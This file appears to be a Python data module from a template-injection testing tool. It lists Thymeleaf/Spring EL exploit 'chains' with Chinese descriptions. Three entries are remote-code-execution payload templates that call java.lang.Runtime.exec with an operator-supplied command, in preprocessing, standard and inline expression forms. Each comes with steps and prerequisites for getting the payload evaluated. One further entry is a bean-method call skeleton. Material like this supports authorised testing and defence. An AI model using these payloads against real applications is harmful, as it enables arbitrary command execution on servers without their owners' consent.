"""Thymeleaf / Spring EL template-context chains."""

from __future__ import annotations

from .base import chain

_EXPR_LIMIT = "需位于可求值的 Thymeleaf 表达式属性/内联文本中，并受 Spring EL 与 Thymeleaf 版本限制。"

CHAINS = (
    chain(
        id="thymeleaf-preprocess-runtime",
        engine="thymeleaf",
        name="Thymeleaf __${...}__ 预处理→Runtime",
        category="rce",
        chain_skeleton="__${T(java.lang.Runtime).getRuntime().exec('{CMD}')}__",
        entry_object="__${...}__ 预处理表达式",
        steps=(
            "构造 __${...}__ 预处理表达式",
            "在预处理阶段求值 T(Runtime).getRuntime().exec('{CMD}')",
            "仅当注入点位于可求值的视图名/片段选择器/预处理属性时生效",
        ),
        engine_version="Thymeleaf 3.x；Spring EL 环境",
        prerequisites=("注入点位于预处理表达式会被求值的位置", "SpEL T()/exec 可用"),
        limitations=_EXPR_LIMIT + " 预处理只在特定属性或视图名/片段选择器处被处理，不是所有 th:* 属性都支持。",
        placeholder_names=("CMD",),
        risk_note="仅适用于可预处理位置；需确认注入点是否进入视图名/片段选择器/预处理属性。",
    ),
    chain(
        id="thymeleaf-spel-runtime",
        engine="thymeleaf",
        name="Thymeleaf ${...}→SpEL Runtime",
        category="rce",
        chain_skeleton="${T(java.lang.Runtime).getRuntime().exec('{CMD}')}",
        entry_object="th:text 等可求值属性中的 ${...}",
        steps=(
            "把表达式放入 th:text/th:if 等可求值属性",
            "SpEL 求值 T(Runtime).getRuntime().exec('{CMD}')",
            "观察页面输出/响应",
        ),
        engine_version="Thymeleaf 3.x + Spring EL",
        prerequisites=("注入点落入 Thymeleaf 可求值属性", "T()/exec 未被 SpEL 限制"),
        limitations="仅当用户输入进入模板表达式而非被当作文本；Thymeleaf 不会对任意文本二次求值。",
        placeholder_names=("CMD",),
        risk_note="前提是注入点本身是可求值表达式属性；直接作为 HTML 文本时不会执行。",
    ),
    chain(
        id="thymeleaf-inline-runtime",
        engine="thymeleaf",
        name="Thymeleaf [[${...}]] 内联→Runtime",
        category="rce",
        chain_skeleton="[[${T(java.lang.Runtime).getRuntime().exec('{CMD}')}]]",
        entry_object="内联文本 [[${...}]]",
        steps=(
            "在 th:inline='text' 等启用的内联上下文中注入 [[${...}]]",
            "SpEL 求值 T(Runtime).getRuntime().exec('{CMD}')",
        ),
        engine_version="Thymeleaf 3.x + Spring EL",
        prerequisites=("内联表达式未被禁用", "所在元素启用文本内联"),
        limitations="默认 HTML 模板可能不解码 [[...]]；需 th:inline 或配置支持。",
        placeholder_names=("CMD",),
        risk_note="内联求值需 th:inline/版本支持，未启用内联时不生效。",
    ),
    chain(
        id="thymeleaf-bean-ref",
        engine="thymeleaf",
        name="Thymeleaf @beanName 引用骨架",
        category="static_call",
        chain_skeleton="${@someBean.{METHOD}('{ARGS}')}",
        entry_object="Spring bean 引用 @someBean",
        steps=(
            "通过 @beanName 语法引用 Spring 容器中的 bean",
            "调用 {METHOD}('{ARGS}')",
            "核对 bean 是否存在、方法是否 public 与参数签名",
        ),
        engine_version="Thymeleaf + Spring 集成（SpringBeanNameResolver）",
        prerequisites=("Spring bean 解析器启用", "someBean 存在且方法可调用"),
        limitations="非 Spring 环境或 Bean 解析受限时不成立；Spring 版本与 bean 名差异需自行核对。",
        placeholder_names=("METHOD", "ARGS"),
        risk_note="依赖 Spring bean 暴露；someBean、方法名与参数均需用户替换。",
    ),
    chain(
        id="thymeleaf-sandbox-note",
        engine="thymeleaf",
        name="Thymeleaf 表达式限制说明",
        category="sandbox_bypass",
        chain_skeleton="<!-- Thymeleaf/Spring 版本与受限表达式求值模式影响 SpEL 能力；th:* 属性、预处理与视图名求值路径不同，版本间阻断行为差异大 -->",
        entry_object="不适用（说明性条目）",
        steps=(
            "确认注入点的属性/文本类型",
            "确认 Spring EL 求值上下文与 Thymeleaf 版本",
            "确认是否有受限表达式求值/模板模式",
        ),
        engine_version="Thymeleaf 3.x + Spring Framework 5/6",
        prerequisites=("已确认 Thymeleaf 版本与表达式上下文", "已确认 Spring EL 安全配置"),
        limitations="说明性条目，不含载荷。",
        placeholder_names=(),
        risk_note="Thymeleaf 部分上下文使用受限表达式求值；版本间差异大，需按实际应用核对。",
    ),
)

__all__ = ["CHAINS"]
